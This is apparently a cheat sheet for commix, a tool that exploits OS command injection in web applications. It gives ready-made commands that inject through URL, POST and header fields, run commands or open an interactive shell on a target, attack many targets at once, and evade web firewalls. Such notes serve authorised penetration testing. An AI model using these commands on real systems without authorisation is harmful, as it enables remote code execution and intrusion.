# Introduction

+ commix (Command Injection Exploiter) is a Python tool that automatically detects and exploits command injection flaws in web params.
+ It tests many injection techniques: classic, blind/time-based, file-write, and supports OS shells, bind/reverse shells, and metadata read.
+ Works via GET/POST parameters, headers (User-Agent, Referer, Cookie), and even can attack file uploads.
+ Similar in spirit to sqlmap but for OS command injection.

# Commands

1. **Test a GET parameter manually:**
```bash
$ commix --url='http://target.com/cmd.php?ip=INJECT_HERE'
```
+ The `INJECT_HERE` marker tells commix which parameter to inject into.

2. **Fully automated batch run (answer prompts with defaults):**
```bash
$ commix -u 'http://target.com/cmd.php?ip=INJECT_HERE' --batch
```

3. **Run a specific OS command once:**
```bash
$ commix -u 'http://target.com/cmd.php?ip=INJECT_HERE' --os-cmd='id'
```

4. **Spawn a full pseudo-terminal shell on the target:**
```bash
$ commix -u 'http://target.com/cmd.php?ip=INJECT_HERE' --os-shell
```

5. **Attack multiple targets at once (multi-target mode):**
```bash
$ commix -m targets.txt
```
+ Each line of `targets.txt` is a full URL containing the `INJECT_HERE` marker.

## Options

+ `--batch` — never ask, choose defaults (great for scripting).
+ `--os-cmd="<cmd>"` — execute a single command and exit.
+ `--os-shell` — interactive pseudo-shell mode.
+ `--random-agent` — randomize the HTTP User-Agent.
+ `--data='ip=INJECT_HERE'` — inject through a POST body instead of the URL.
+ `--user-agent` / `--referer` / `--cookie='INJECT_HERE'` — inject via headers.
+ `--host / --ttl` — tune time-based blind detection delays.

## Notes

+ If the target is behind WAF, try `--random-agent` plus `--tamper` scripts under `tamper/` folder.
+ Time-based blind injection is slow — raise `--ttl` when the link is laggy, or use `-t 30` timeouts.
+ Combine with `-o` to save the session and resume later.
+ Kali: `apt install commix`.
+ Arch: `yay -S commix` (AUR package) or `git clone https://github.com/commixproject/commix` and run `./commix.py`.
